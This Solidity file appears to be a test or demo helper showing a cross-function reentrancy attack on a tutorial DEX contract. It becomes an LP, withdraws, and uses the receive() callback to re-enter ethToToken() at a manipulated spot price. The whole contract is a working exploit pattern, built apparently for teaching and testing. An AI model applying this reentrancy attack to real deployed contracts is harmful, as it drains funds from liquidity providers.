// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "../DEX.sol";

/**
 * @notice Test/demo helper for a cross-function reentrancy in the Part 1 DEX.
 *         DEX.withdraw() sends ETH with `call` BEFORE transferring the LP's tokens. Inside that callback the
 *         pool's ETH balance already dropped but its token balance did not, so the spot price of BAL in ETH
 *         is temporarily too low. The attacker re-enters ethToToken() at that moment.
 */
contract V1WithdrawReentrancy {
    DEX public immutable dex;
    IERC20 public immutable token;

    uint256 private swapEth;
    bool private attacking;

    constructor(address dexAddress, address tokenAddress) {
        dex = DEX(dexAddress);
        token = IERC20(tokenAddress);
    }

    /// @notice become an LP (the contract must already hold enough BAL)
    function provide() external payable {
        token.approve(address(dex), type(uint256).max);
        dex.deposit{ value: msg.value }();
    }

    /// @param reenter if false, do the same two steps honestly: withdraw first, then swap
    function attack(uint256 ethForSwap, bool reenter) external {
        swapEth = ethForSwap;
        uint256 lp = dex.getLiquidity(address(this));
        if (reenter) {
            attacking = true;
            dex.withdraw(lp);
            attacking = false;
        } else {
            dex.withdraw(lp);
            dex.ethToToken{ value: ethForSwap }();
        }
    }

    receive() external payable {
        if (attacking) {
            attacking = false;
            dex.ethToToken{ value: swapEth }();
        }
    }
}
